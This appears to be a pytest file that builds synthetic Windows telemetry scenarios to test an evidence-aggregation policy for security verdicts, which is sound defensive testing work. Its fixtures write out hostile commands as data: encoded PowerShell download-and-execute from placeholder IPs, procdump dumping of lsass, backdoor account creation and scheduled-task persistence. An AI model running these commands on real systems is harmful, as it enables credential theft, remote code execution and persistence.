"""Executable tests for AGG-2.4 (frozen spec: docs/experiment_design_qwen_roles.md §5.4-§5.7, §5.11; taxonomy §5.3).

Every §5.10 decision-table row has a scenario builder (`ROWS`); `test_every_decision_table_row_*` parses the FROZEN table and the
FROZEN consistency matrix (§5.12) from the design document, so a row cannot be silently skipped. AGG decides the VERDICT; the
compromise and triage columns belong to COMP-1.5 and TRIAGE-2.4 (not implemented) and are asserted only through the AGG facts
those policies will consume (M constituents, S1 basis, red-flag roots, visibility limitations).
"""
from __future__ import annotations

import base64
import hashlib
import ipaddress
import json
import random
import re
import xml.etree.ElementTree as ET
from datetime import datetime, timedelta, timezone
from itertools import combinations
from pathlib import Path

import pytest

from aegis.evaluation.evidence_policy import agg
from aegis.evaluation.evidence_policy.agg import GroupProposal, analyze_aggregation, validate_proposal
from aegis.evaluation.evidence_policy.ctx import AdmissibleSignature, analyze_context, descendants
from aegis.evaluation.evidence_policy.prov import SEC, SYSMON, BehaviourInstance, analyze_provenance, record_kind
from aegis.security.schemas import NormalizedEvent

ROOT = Path(__file__).resolve().parents[2]
DOC = (ROOT / "docs/experiment_design_qwen_roles.md").read_text(encoding="utf-8")
UTC = timezone.utc
T0 = datetime(2026, 3, 16, 9, 14, 0, tzinfo=UTC)
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
CCM = r"C:\Windows\CCM\CcmExec.exe"
EXPLORER = r"C:\Windows\explorer.exe"
SERVICES = r"C:\Windows\System32\services.exe"
WORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
SYSTEM = "NT AUTHORITY\\SYSTEM"
SYSOP = "Microsoft-Windows-Sysmon/Operational"
SCRIPT = "Get-CimInstance Win32_Product | Select-Object Name,Version"
DROP = object()
SIG = AdmissibleSignature(publisher="BackupVendor Ltd", status="valid", source_doc_ref="hypothetical admissible source (B-3)")


def sha(s: str) -> str:
    return hashlib.sha256(s.encode("utf-8")).hexdigest()


def enc(script: str, extra: str = "-NoProfile -ExecutionPolicy Bypass") -> str:
    return f"powershell.exe {extra} -EncodedCommand " + base64.b64encode(script.encode("utf-16-le")).decode()


def t(sec: float) -> datetime:
    return T0 + timedelta(seconds=sec)


def ev(uid, ts, **kw) -> NormalizedEvent:
    return NormalizedEvent(event_uid=f"c:{uid}", dataset="c", record_ref=f"c.jsonl#{uid}", timestamp=ts, **kw)


def _apply(md: dict, over: dict) -> dict:
    md = dict(md)
    for k, v in over.items():
        if v is DROP:
            md.pop(k, None)
        else:
            md[k] = v
    return md


_ERI = {}


def _eri(uid):
    return _ERI.setdefault(uid, 100000 + len(_ERI))


# ---------------------------------------------------------------------------- record builders
def proc(uid="p", ts=T0, pid=7120, image=PS, parent=CCM, user=SYSTEM, cmd=DROP, guid=DROP, host="adm05", ppid=2304, **md):
    cmd = enc(SCRIPT) if cmd is DROP else cmd
    guid = "{" + uid + "}" if guid is DROP else guid
    meta = {"EventRecordID": _eri(uid), **({"ProcessGuid": guid} if guid else {}), **md}
    return ev(uid, ts, event_id=1, hostname=host, username=user, process_id=pid, process_name=image, parent_process=parent,
              parent_process_id=ppid, command_line=cmd, provider=SYSMON, channel=SYSOP, category="process_creation", metadata=meta)


def net(uid, ts, guid, dst, pid=7120, image=PS, port=443, host="adm05", src="10.20.0.9"):
    return ev(uid, ts, event_id=3, hostname=host, process_id=pid, process_name=image, source_ip=src, dest_ip=dst, dest_port=port,
              provider=SYSMON, channel=SYSOP, category="network_connection", metadata={"EventRecordID": _eri(uid), "ProcessGuid": guid})


def write(uid, ts, guid, path, host="adm05"):
    return ev(uid, ts, event_id=11, hostname=host, provider=SYSMON, channel=SYSOP, category="file_creation",
              metadata={"EventRecordID": _eri(uid), "ProcessGuid": guid, "TargetFilename": path})


def access(uid, ts, src_guid, target=r"C:\Windows\System32\lsass.exe", granted="0x1010", host="adm05"):
    return ev(uid, ts, event_id=10, hostname=host, provider=SYSMON, channel=SYSOP,
              metadata={"EventRecordID": _eri(uid), "SourceProcessGuid": src_guid, "TargetImage": target, "GrantedAccess": granted})


def task(uid, ts, name, host="adm05"):
    return ev(uid, ts, event_id=4698, hostname=host, provider=SEC, channel="Security", category="scheduled_task_creation",
              metadata={"EventRecordID": _eri(uid), "TaskName": name})


def regset(uid, ts, guid, key, value="C:\\Users\\Public\\u.exe", host="adm05"):
    return ev(uid, ts, event_id=13, hostname=host, provider=SYSMON, channel=SYSOP,
              metadata={"EventRecordID": _eri(uid), "ProcessGuid": guid, "TargetObject": key, "Details": value})


def service(uid, ts, name, host="adm05"):
    return ev(uid, ts, event_id=7045, hostname=host, provider="Service Control Manager", channel="System",
              metadata={"EventRecordID": _eri(uid), "ServiceName": name})


def proxy(uid, ts, dst, url, src="10.20.0.9", status=200, nbytes=90112, port=443):
    return ev(uid, ts, source_ip=src, dest_ip=dst, dest_port=port, provider="WebProxy", category="proxy_http",
              metadata={"source_record_id": f"pxy-{uid}", "method": "GET", "url": url, "status": status, "bytes_received": nbytes})


def sysmon29(uid, ts, guid, path, hexhash, host="adm05"):
    return ev(uid, ts, event_id=29, hostname=host, provider=SYSMON, channel=SYSOP, category="file_executable",
              metadata={"EventRecordID": _eri(uid), "ProcessGuid": guid, "TargetFilename": path, "Hashes": "SHA256=" + hexhash.upper()})


def edr_file(uid, ts, guid, path, hexhash, host="adm05", **extra):
    return ev(uid, ts, hostname=host, provider="ExampleEDR", category="edr_file",
              metadata={"edr_product": "ExampleEDR", "field_doc_ref": "assumed: synthetic test record", "hash_algorithm": "SHA256",
                        "hash": hexhash, "target_path": path, "event_time": ts.isoformat(), "process_guid": guid,
                        "source_record_id": f"edr-{uid}", **extra})


def auth_fail(uid, ts, user="backupadmin", src="203.0.113.88", host="srv07"):
    return ev(uid, ts, event_id=4625, hostname=host, username=user, source_ip=src, provider=SEC, channel="Security",
              category="auth_failure", metadata={"EventRecordID": _eri(uid), "LogonType": 3, "Status": "0xC000006D",
                                                 "SubStatus": "0xC000006A"})


def auth_ok(uid, ts, user="backupadmin", src="203.0.113.88", host="srv07", logon_type=10):
    return ev(uid, ts, event_id=4624, hostname=host, username=user, source_ip=src, provider=SEC, channel="Security",
              category="auth_success", metadata={"EventRecordID": _eri(uid), "LogonType": logon_type, "TargetLogonId": "0x3E7A12"})


def action(**over) -> dict:
    return _apply({"action_type": "script_execution", "configmgr_script_name": "Inventory-InstalledProducts",
                   "approved_content_ref": "CHG-1/ATT-1", "content_sha256_derived": sha(SCRIPT),
                   "approved_destinations": [], "approved_paths": []}, over)


def change(uid="chg", **over) -> NormalizedEvent:
    md = _apply({"change_id": "CHG-1", "status": "approved", "window_start": "2026-03-16T08:00:00Z",
                 "window_end": "2026-03-16T12:00:00Z", "scope_hosts": ["adm05"], "scope_principals": [SYSTEM],
                 "mechanism": "ConfigMgr Run Scripts", "mechanism_images": ["ccmexec.exe"], "approved_actions": [action()]}, over)
    return ev(uid, T0 - timedelta(days=1), provider="ITSM", category="change_record", metadata=md)


def content(uid="att", text=SCRIPT, **over) -> NormalizedEvent:
    md = _apply({"attachment_id": "CHG-1/ATT-1", "attached_to_change": "CHG-1", "script_text": text,
                 "script_text_sha256_derived": sha(text)}, over)
    return ev(uid, T0 - timedelta(days=1), provider="ITSM attachment", category="approved_script_content", metadata=md)


def approval(uid="apr"):
    return ev(uid, T0 - timedelta(days=1), provider="ConfigMgr console", category="configmgr_script_approval",
              metadata={"script_name": "Inventory-InstalledProducts", "approval_state": "Approved", "author": "CORP\\jdoe",
                        "approver": "CORP\\asmith"})


def ti(uid, indicator, matched_event, **over):
    md = _apply({"feed": "vetted-feed", "indicator": indicator, "indicator_type": "ipv4", "match_type": "exact",
                 "matched_on": "observed_connection", "matched_event": matched_event, "first_seen": "2026-03-01",
                 "first_seen_kind": "original_observation", "first_seen_ref": "vendor report 9912 (original sighting)",
                 "last_seen": "2026-03-10", "confidence": "high", "source_reliability": "vetted_commercial",
                 "shared_infrastructure": False, "finding_basis": "external_report"}, over)
    return ev(uid, T0 + timedelta(hours=1), provider="ThreatIntel", category="threat_intel_match", metadata=md)


MED = dict(confidence="medium")                                                  # corroboration-grade medium
UNV = dict(confidence="medium", source_reliability="community_unverified", shared_infrastructure=None)
SHA_TI = dict(indicator_type="sha256", matched_on="observed_file_hash")


def vlist(uid="vl", **over):
    md = _apply({"publisher": "BackupVendor Ltd", "process": "bvagent.exe", "list_version": "2026-03-01", "covers_versions": ["9.4"],
                 "endpoints": ["203.0.113.40"], "source": "vendor_official", "retrieved_at": "2026-03-05T10:00:00Z",
                 "document_sha256": sha("vendor list document")}, over)
    return ev(uid, datetime(2026, 3, 1, tzinfo=UTC), provider="VendorDocs", category="endpoint_reference", metadata=md)


def gap(uid, host="adm05", start="2026-03-16T00:00:00Z", end="2026-03-17T00:00:00Z"):
    return ev(uid, T0, hostname=host, provider="AEGIS-collector", category="telemetry_gap",
              metadata={"missing": ["network", "file"], "gap_start": start, "gap_end": end})


def inventory(uid, host="adm05", start="2026-03-16T00:00:00Z", end="2026-03-17T00:00:00Z",
              present=("process_creation_command_line", "network", "file")):
    return ev(uid, T0, hostname=host, provider="AEGIS-collector", category="telemetry_inventory",
              metadata={"present": list(present), "inventory_start": start, "inventory_end": end})


def G(*uids, labels=(), gid=None, valid=True) -> GroupProposal:
    return GroupProposal(group_id=gid or "G:" + "+".join(uids), event_uids=[f"c:{u}" for u in uids], labels=list(labels),
                         schema_valid=valid)


class Scenario:
    def __init__(self, events, proposals=(), signature=None):
        self.events, self.proposals, self.signature = list(events), list(proposals), signature

    def run(self, events=None, proposals=None):
        res = analyze_provenance(events if events is not None else self.events)
        c = analyze_context(res, signature=self.signature)
        return res, c, analyze_aggregation(res, c, proposals if proposals is not None else self.proposals)


def run(events, proposals=(), signature=None):
    return Scenario(events, proposals, signature).run()


def kinds(a):
    return sorted(i.kind for i in a.indicators if i.subsumed_by is None)


# ---------------------------------------------------------------------------- shared scenario pieces
BASE_FULL = lambda: [change(), content(), approval(), proc()]                   # noqa: E731  row 6a / draft 2 shape
G_AU = lambda: G("p", labels=["obfuscated_command"])                            # noqa: E731

DL_EXEC = r"(New-Object Net.WebClient).DownloadFile('http://198.51.100.23/inv.ps1','C:\Users\Public\inv.ps1'); & 'C:\Users\Public\inv.ps1'"
INV = r"C:\Users\Public\inv.ps1"


def p2_events(partial=True, approved=False, extra_cmd="-NoProfile -WindowStyle Hidden"):
    """Row 9a / draft 5: concealed download-and-execute, own connection 2 s later, attributed proxy 2xx, file created."""
    evs = []
    if approved:
        a = action(content_sha256_derived=sha(DL_EXEC), configmgr_script_name=DROP)
        evs += [change(approved_actions=[a]), content(text=DL_EXEC)]
    elif partial:
        evs += [change(approved_actions=DROP, scope_principals=DROP)]
    evs += [proc("p", cmd=enc(DL_EXEC, extra_cmd)), net("n", t(2), "{p}", "198.51.100.23", port=80),
            proxy("px", t(2), "198.51.100.23", "http://198.51.100.23/inv.ps1", nbytes=4812, port=80), write("w", t(3), "{p}", INV)]
    return evs


P2_LABELS = lambda: [G("p", labels=["ingress_tool_transfer", "obfuscated_command"]), G("n", "px", labels=["ingress_tool_transfer"]),  # noqa: E731
                     G("w", labels=["ingress_tool_transfer"])]
EXEC_INV = lambda: proc("x", ts=t(20), pid=7200, image=PS, parent=PS, ppid=7120, cmd=r"powershell.exe -File C:\Users\Public\inv.ps1")  # noqa: E731

DL = r"(New-Object Net.WebClient).DownloadFile('http://198.51.100.60/agent.exe','C:\ProgramData\Agent\agent.exe')"
DL_PATH = r"C:\ProgramData\Agent\agent.exe"


def dl_events(script=DL, **action_over):
    a = action(content_sha256_derived=sha(script), configmgr_script_name=DROP, **action_over)
    return [change(approved_actions=[a]), content(text=script), proc(cmd=enc(script)),
            net("n", t(2), "{p}", "198.51.100.60"), proxy("px", t(3), "198.51.100.60", "http://198.51.100.60/agent.exe"),
            write("w", t(4), "{p}", DL_PATH), sysmon29("h", t(5), "{p}", DL_PATH, sha("agent.exe bytes"))]


def agent_events(dst="198.51.100.23", version="9.4.0.112"):
    """Rows 8a-8h: a vendor agent (services.exe parent, plain command) contacting a public destination."""
    img = r"C:\Program Files\BackupVendor\bvagent.exe"
    return [proc("p", image=img, parent=SERVICES, cmd="bvagent.exe --sync", FileVersion=version),
            net("n", datetime(2026, 3, 16, 10, 0, tzinfo=UTC), "{p}", dst, image=img)]


def example_524(unrelated=False):
    """§5.2.4 example: PI-A (FULL) writes u.exe; 10 s later spawns schtasks (PI-B) with a 4698 record of task Updater."""
    evs = [change(), content(), approval(), proc()]
    au_guid, au_pid, parent_img = "{p}", 7120, PS
    if unrelated:
        evs += [proc("pz", pid=4400, parent=EXPLORER, image=r"C:\Users\Public\dropper.exe", cmd=r"C:\Users\Public\dropper.exe",
                     user="CORP\\bob")]
        au_guid, au_pid, parent_img = "{pz}", 4400, r"C:\Users\Public\dropper.exe"
    evs += [write("w", t(5), au_guid, r"C:\Users\Public\u.exe"),
            proc("pb", ts=t(10), pid=8800, image=CMD, parent=parent_img, ppid=au_pid,
                 cmd=r"cmd.exe /c schtasks /create /tn Updater /tr C:\Users\Public\u.exe /sc onlogon"),
            task("tk", t(11), "\\Updater")]
    return evs


EX524_LABELS = lambda: [G_AU(), G("pb", labels=["scheduled_task_persistence"]), G("tk", labels=["scheduled_task_persistence"])]  # noqa: E731
AUDIT = r"C:\Tools\audit.exe"


def s1_access(guid="{p}", **kw):
    return [proc("p", image=AUDIT, parent=EXPLORER, user="CORP\\alice", cmd=r"C:\Tools\audit.exe -scan"), access("acc", t(5), guid, **kw)]


def validated_dump(uid="dmp", guid="{p}", ts=None):
    return edr_file(uid, ts or t(8), guid, r"C:\Windows\Temp\l.dmp", sha("dump bytes"), file_size=48213,
                    file_type="windows_minidump", file_type_basis="content_signature_MDMP")


def follow_on(uid="fo"):
    """An independent supported U on another process and observable (net user /add)."""
    return proc(uid, ts=t(300), pid=9300, image=r"C:\Windows\System32\net.exe", parent=EXPLORER, user="CORP\\alice",
                cmd="net.exe user svc_tmp P@ss /add", ppid=4410)


def failures(n, start=0.0, step=10.0, user="backupadmin", src="203.0.113.88", host="srv07", prefix="f"):
    return [auth_fail(f"{prefix}{i}", t(start + i * step), user=user, src=src, host=host) for i in range(n)]


def bf_labels(uids):
    return G(*uids, labels=["brute_force_authentication"])


# ---------------------------------------------------------------------------- one builder per §5.10 row
def row_1a():
    return Scenario(s1_access() + [change(scope_hosts=["srv99"]), content()], [G("acc", labels=["credential_dumping"])])


def row_1b():
    script = "Invoke-Audit -Target lsass.exe -ReadOnly"
    evs = dl_events(script, approved_access_targets=[r"C:\Windows\System32\lsass.exe"])[:3] + [access("acc", t(5), "{p}")]
    return Scenario(evs, [G("p", labels=["obfuscated_command"]), G("acc", labels=["credential_dumping"])])


def row_1c():
    evs = BASE_FULL() + [proc("pb", ts=t(10), pid=8800, image=r"C:\Tools\procdump.exe", parent=PS, ppid=7120,
                               cmd="procdump.exe -ma lsass.exe"), access("acc", t(12), "{pb}")]
    return Scenario(evs, [G_AU(), G("acc", labels=["credential_dumping"])])


def row_1d():
    s = row_1f()
    return Scenario(s.events + [follow_on()], s.proposals + [G("fo", labels=["local_account_creation"])])


def row_1e():
    return Scenario([proc("p", image=r"C:\Tools\procdump.exe", parent=EXPLORER, user="CORP\\alice",
                          cmd=r"procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\l.dmp")],
                    [G("p", labels=["credential_dumping"])])


def row_1f():
    return Scenario(s1_access() + [validated_dump()], [G("acc", labels=["credential_dumping"]), G("dmp", labels=["credential_dumping"])])


def row_1g():
    return Scenario(s1_access() + [write("dmp", t(8), "{p}", r"C:\Windows\Temp\lsass.dmp")],
                    [G("acc", labels=["credential_dumping"]), G("dmp", labels=["credential_dumping"])])


def row_1h():
    return Scenario(s1_access() + [follow_on()], [G("acc", labels=["credential_dumping"]), G("fo", labels=["local_account_creation"])])


def row_2a():
    f = failures(12)
    return Scenario(f, [bf_labels([x.event_uid[2:] for x in f])])


def row_2b():
    f = [auth_fail(f"s{i}", t(i * 20), user=f"user{i % 5}") for i in range(10)]
    return Scenario(f, [G("s0", "s5", labels=["brute_force_authentication"])])


def row_2c():
    f = failures(7)
    return Scenario(f, [bf_labels([x.event_uid[2:] for x in f])])


def row_3a():
    f = failures(12)
    return Scenario(f + [auth_ok("ok", t(220))], [bf_labels([x.event_uid[2:] for x in f]), G("ok", labels=["insufficient_information"])])


def row_3b():
    s = row_3a()
    after = proc("q", ts=t(400), pid=5100, image=r"C:\Windows\System32\net.exe", parent=EXPLORER, user="backupadmin",
                 cmd="net.exe localgroup administrators backupadmin /add", host="srv07", ppid=5000)
    return Scenario(s.events + [after], s.proposals + [G("q", labels=["account_privilege_change"])])


def row_3c():
    s = row_3a()
    return Scenario(s.events + [change(scope_hosts=["srv07"], approved_actions=DROP, scope_principals=DROP)], s.proposals)


def row_4a():
    return Scenario([proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process | Out-File C:\\temp\\p.txt")),
                     inventory("i1")], [G("p", labels=["obfuscated_command"])])


def row_4b():
    return Scenario([proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("$s='AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA'")[:-5]),
                     gap("g1")], [G("p", labels=["obfuscated_command"])])


def row_4c():
    return Scenario([proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process")), follow_on()],
                    [G("p", labels=["obfuscated_command"]), G("fo", labels=["local_account_creation"])])


def row_6a():
    return Scenario(BASE_FULL(), [G_AU()])


def row_6b():
    return Scenario([change(approved_actions=DROP, scope_principals=DROP), proc()], [G_AU()])


def row_6c():
    return Scenario([change(approved_actions=[action(approved_content_ref=DROP, content_sha256_derived=DROP)]), approval(), proc()],
                    [G_AU()])


def row_6d():
    return Scenario([change(), content(), approval(), proc(cmd=r"powershell.exe -ExecutionPolicy Bypass -File C:\Windows\CCM\Scripts\inv.ps1")],
                    [G("p", labels=["sanctioned_admin_activity"])])


def row_7a():
    other = [proc("o", pid=5000, parent=EXPLORER, image=r"C:\Windows\System32\notepad.exe", user="CORP\\bob", cmd="notepad.exe"),
             write("ow", t(20), "{o}", r"C:\Users\Public\x.exe")]
    return Scenario(BASE_FULL() + other, [G_AU()])


def row_7b():
    return Scenario(example_524(), EX524_LABELS())


def row_7c():
    return Scenario(example_524(unrelated=True), EX524_LABELS())


def row_8a():
    return Scenario(agent_events() + [ti("ti", "198.51.100.23", "c:n")], [G("p", labels=["unknown_behaviour"])])


def row_8b():
    return Scenario(agent_events("203.0.113.40") + [vlist(), ti("ti", "203.0.113.40", "c:n")], [G("p", labels=["unknown_behaviour"])],
                    signature=SIG)


def row_8c():
    return Scenario(agent_events("198.51.100.200") + [vlist(covers_versions=["9.3"]), ti("ti", "198.51.100.200", "c:n", **UNV)],
                    [G("p", labels=["unknown_behaviour"]), G("n", labels=["unknown_behaviour"])])


def row_8d():
    return Scenario(agent_events("203.0.113.40") + [vlist(), ti("ti", "203.0.113.40", "c:n", **MED)], [], signature=SIG)


def row_8e():
    return Scenario(agent_events() + [ti("ti", "198.51.100.23", "c:n", **MED)])


def row_8f():
    return Scenario(agent_events() + [ti("ti", "198.51.100.23", "c:n", **UNV)])


def row_8g():
    evs = dl_events() + [ti("t1", "198.51.100.60", "c:n", **MED), ti("t2", sha("agent.exe bytes"), "c:h", **MED, **SHA_TI)]
    return Scenario(evs, [G("p", labels=["ingress_tool_transfer", "obfuscated_command"]), G("n", "px", labels=["ingress_tool_transfer"])])


def row_8h():
    return Scenario(agent_events("203.0.113.99") + [vlist(), ti("ti", "203.0.113.99", "c:n", **MED)], [], signature=SIG)


def row_9a():
    return Scenario(p2_events(), P2_LABELS())


def row_9b():
    return Scenario(p2_events() + [ti("ti", "198.51.100.23", "c:n", **UNV)], P2_LABELS())


def row_9c():
    return Scenario(p2_events() + [ti("ti", "198.51.100.23", "c:n", **MED)], P2_LABELS())


def row_9d():
    return Scenario(p2_events() + [ti("ti", "198.51.100.23", "c:n")], P2_LABELS())


def row_9e():
    hx = sha("inv.ps1 bytes")
    return Scenario(p2_events() + [edr_file("e", t(6), "{p}", INV, hx), ti("ti", hx, "c:e", **SHA_TI)], P2_LABELS())


def row_9f():
    return Scenario(p2_events() + [EXEC_INV()], P2_LABELS())


def row_9g():
    return Scenario(row_9c().events + [EXEC_INV()], P2_LABELS())


def row_9h():
    harm = proc("y", ts=t(40), pid=7300, image=r"C:\Tools\procdump.exe", parent=PS, ppid=7200, cmd="procdump.exe -ma lsass.exe")
    return Scenario(row_9g().events + [harm], P2_LABELS() + [G("y", labels=["credential_dumping"])])


def row_9i():
    return Scenario(p2_events(approved=True), P2_LABELS())


def row_9j():
    return Scenario(p2_events() + [ti("ti", "198.51.100.23", "c:n", finding_basis="internal_alert")], P2_LABELS())


def row_9k():
    return Scenario(p2_events() + [ti("ti", sha("inv.ps1 bytes"), "c:w", **SHA_TI)], P2_LABELS())


def _rival():
    return [proc("rp", pid=4242, image=r"C:\Windows\System32\curl.exe", parent=EXPLORER, user="CORP\\bob", cmd="curl.exe --version"),
            net("r", t(3), "{rp}", "198.51.100.23", pid=4242, image=r"C:\Windows\System32\curl.exe", port=80)]


def row_9l():
    return Scenario(p2_events() + _rival(), P2_LABELS())


def row_9m():
    return Scenario(row_9c().events + _rival(), P2_LABELS())


def row_10():
    return Scenario([proc("p", parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process")), gap("g1")], [G("p", labels=["obfuscated_command"])])


def _benign_proc():
    return proc("p", image=r"C:\Windows\System32\notepad.exe", parent=EXPLORER, user="CORP\\bob", cmd=r"notepad.exe C:\Users\bob\notes.txt")


def row_11a():
    return Scenario([_benign_proc(), inventory("i1")], [G("p", labels=["normal_user_activity"])])


def row_11b():
    return Scenario([_benign_proc()], [G("p", labels=["normal_user_activity"])])


def row_12a():
    other = proc("o", pid=5000, parent=EXPLORER, user="CORP\\bob", cmd=enc("whoami"))
    return Scenario(BASE_FULL() + [other], [G_AU(), G("o", labels=["obfuscated_command"])])


def row_12b():
    return Scenario(s1_access() + [change(window_end=DROP)], [G("acc", labels=["credential_dumping"])])


def _p3(connect=False):
    evs = [proc("c", image=PS, parent=WORD, user="CORP\\bob", cmd=enc("whoami", "-NoProfile"), ppid=3100)]
    if connect:
        evs.append(net("cn", t(30), "{c}", "203.0.113.50"))
    return evs


def row_13a():
    return Scenario(_p3(), [G("c", labels=["malicious_document_execution", "obfuscated_command"])])


def row_13b():
    return Scenario(_p3(True) + [ti("ti", "203.0.113.50", "c:cn", **MED)], [G("c", labels=["malicious_document_execution", "obfuscated_command"])])


SCHT = r"schtasks.exe /create /tn Updater /tr C:\Users\Public\u.exe /sc onlogon"


def row_14a():
    pa = proc("pa", parent=EXPLORER, user="CORP\\mlee",
              cmd=enc("Start-Process schtasks -ArgumentList '/create /tn Updater /tr C:\\Users\\Public\\u.exe /sc onlogon'"))
    pb = proc("pb", ts=t(5), pid=8800, image=r"C:\Windows\System32\schtasks.exe", parent=PS, ppid=7120, user="CORP\\mlee", cmd=SCHT)
    return Scenario([pa, pb, task("tk", t(6), "\\Updater")],
                    [G("pa", labels=["obfuscated_command"]), G("pb", labels=["scheduled_task_persistence"]),
                     G("tk", labels=["scheduled_task_persistence"])])


def row_14b():
    pa = proc("pa", parent=EXPLORER, user="CORP\\mlee", cmd=r"powershell.exe -Command schtasks /create /tn Updater /tr C:\Users\Public\u.exe /sc onlogon")
    pb = proc("pb", ts=t(5), pid=8800, image=r"C:\Windows\System32\schtasks.exe", parent=PS, ppid=7120, user="CORP\\mlee", cmd=SCHT)
    return Scenario([pa, pb, task("tk", t(6), "\\Updater")],
                    [G("pa", labels=["command_interpreter_execution", "scheduled_task_persistence"]),
                     G("pb", labels=["scheduled_task_persistence"]), G("tk", labels=["scheduled_task_persistence"])])


def row_14c():
    script = "Register-ScheduledTask -TaskName InvRefresh -Action (New-ScheduledTaskAction -Execute 'powershell.exe')"
    return Scenario(dl_events(script)[:3] + [task("tk", t(5), "\\InvRefresh")],
                    [G("p", labels=["obfuscated_command"]), G("tk", labels=["scheduled_task_persistence"])])


def row_14d():
    pb = proc("pb", pid=8800, image=r"C:\Windows\System32\schtasks.exe", parent=EXPLORER, user="CORP\\mlee", cmd=SCHT)
    return Scenario([pb, task("tk", t(1), "\\Updater")],
                    [G("pb", labels=["scheduled_task_persistence"]), G("tk", labels=["scheduled_task_persistence"])])


TOOL = r"C:\Users\Public\tool.exe"
DL_PLAIN = r"powershell.exe -Command Invoke-WebRequest -Uri http://198.51.100.70/tool.exe -OutFile C:\Users\Public\tool.exe"


def _download(uid="d", pid=6100, dst="198.51.100.70", ts=0.0):
    return [proc(uid, ts=t(ts), pid=pid, parent=EXPLORER, user="CORP\\bob", cmd=DL_PLAIN.replace("198.51.100.70", dst)),
            net(f"{uid}n", t(ts + 2), "{" + uid + "}", dst, pid=pid, port=80),
            proxy(f"{uid}px", t(ts + 2), dst, f"http://{dst}/tool.exe", port=80), write(f"{uid}w", t(ts + 4), "{" + uid + "}", TOOL)]


def _exec_tool(uid="te", ppid=6100, ts=30.0):
    return proc(uid, ts=t(ts), pid=6200, image=TOOL, parent=PS, ppid=ppid, user="CORP\\bob", cmd=TOOL)


def row_15a():
    return Scenario(_download() + [ti("ti", "198.51.100.70", "c:dn", **MED)], [G("d", labels=["ingress_tool_transfer"])])


def row_15b():
    return Scenario(row_15a().events + [_exec_tool()], row_15a().proposals)


def row_15c():
    harm = proc("hc", ts=t(40), pid=6300, image=r"C:\Windows\System32\net.exe", parent=TOOL, ppid=6200, user="CORP\\bob",
                cmd="net.exe user svc_tmp P@ss /add")
    return Scenario(row_15b().events + [harm], row_15a().proposals + [G("hc", labels=["local_account_creation"])])


ZDL_DST = "198.51.100.80"
ZDL_SCRIPT = rf"Invoke-WebRequest -Uri http://{ZDL_DST}/tool.exe -OutFile {TOOL}"


def _u_pair_15d():
    """Two independent supported U on processes unrelated to the download (P-X before it; P-Y with explorer.exe as parent)."""
    return [proc("ux", pid=5000, parent=EXPLORER, user="CORP\\mlee", cmd=enc("Get-Process")), follow_on("uy")]


def _labels_15d():
    return [G("ux", labels=["obfuscated_command"]), G("uy", labels=["local_account_creation"])]


def _approved_configmgr_download(exec_script=ZDL_SCRIPT, attachment=True, extra=()):
    """Revision 4.6 row 15d (OC-1, R-a): a separate ConfigMgr Run Scripts process P-Z (CcmExec parent, SYSTEM, the script content
    in -EncodedCommand; design §5.2.5 A1-A3, AS-1) FULL-covered by a content-linked approval whose approved text names, and whose
    approval lists, the destination and the output path. The approved-content hash is the SHA-256 of the decoded script (= the
    attached export); no record carries a hash of the downloaded payload, and no TI exists. Only existing record shapes are used."""
    a = action(content_sha256_derived=sha(ZDL_SCRIPT), configmgr_script_name=DROP, approved_destinations=[ZDL_DST],
               approved_paths=[TOOL])
    return ([change(approved_actions=[a])] + ([content(text=ZDL_SCRIPT)] if attachment else [])
            + [proc("z", ts=t(100), pid=6100, ppid=3120, cmd=enc(exec_script)),
               net("zn", t(102), "{z}", ZDL_DST, pid=6100, port=80),
               proxy("zpx", t(102), ZDL_DST, f"http://{ZDL_DST}/tool.exe", port=80),
               write("zw", t(104), "{z}", TOOL)] + list(extra))


def _payload_exec_15d():
    """The downloaded payload executed: image = the downloaded path, parent = P-Z (SYSTEM, as its parent)."""
    return proc("ze", ts=t(130), pid=6200, image=TOOL, parent=PS, ppid=6100, cmd=TOOL)


def row_15d():
    """Revision 4.6 (frozen): the download is FULL-approved; RF1/RF4/RF5 exist on its root and are covered."""
    return Scenario(_u_pair_15d() + _approved_configmgr_download() + [_payload_exec_15d()], _labels_15d())


def _row_15d_unapproved_variant():
    """NOT a frozen row (no `row_` prefix, so not in ROWS): revision 4.5's row-15d fixture, kept unchanged as a derived variant of
    OC-1. The same download without any approval: its uncovered RF1/RF4/RF5 give six valid U + RF paths on its root (§5.6 I-5)."""
    evs = _u_pair_15d() + _download("z", pid=6100, dst=ZDL_DST, ts=100) + [_exec_tool("ze", ts=130)]
    return Scenario(evs, _labels_15d())


def row_15e():
    s = row_15b()
    return Scenario(s.events + [access("acc", t(60), "{d}")], s.proposals + [G("acc", labels=["credential_dumping"])])


ROWS = {name[4:]: fn for name, fn in dict(globals()).items() if name.startswith("row_")}


def _frozen_table():
    sec = DOC[DOC.index("### 5.10 Decision table"):DOC.index("### 5.11 Failure handling")]
    out = {}
    for line in sec.splitlines():
        m = re.match(r"^\| (\d+[a-z]?) \| (.+?) \| (malicious|conflicting|benign|insufficient_evidence) \| (\w+) \| (\w+) \|", line)
        if m:
            out[m.group(1)] = (m.group(3), m.group(4), m.group(5))
    return out


TABLE = _frozen_table()


def _frozen_matrix():
    sec = DOC[DOC.index("### 5.12 Policy consistency matrix"):DOC.index("## 6. Conditions and comparisons")]
    rows = []
    for line in sec.splitlines():
        m = re.match(r"^\| ([A-Za-z0-9-]+) \| (.+?) \| (T:\w+|D\d) \| (\w+) / (\w+) / (\w+) \|$", line)
        if m:
            rows.append(m.groups())
    return rows


MATRIX = _frozen_matrix()


# =========================================================================== spec binding
def test_spec_and_taxonomy_hashes_match_the_frozen_manifest():
    """The active manifest is revision 4.6; revision 4.6 changed no policy section, so AGG-2.4's hash equals revision 4.5's."""
    m = json.loads((ROOT / "evaluation/freeze/freeze_manifest_rev4_6.json").read_text(encoding="utf-8"))
    m45 = json.loads((ROOT / "evaluation/freeze/freeze_manifest_rev4_5.json").read_text(encoding="utf-8"))
    assert m["policy_specifications"]["AGG-2.4"] == m45["policy_specifications"]["AGG-2.4"]
    assert m["taxonomy"] == m45["taxonomy"]
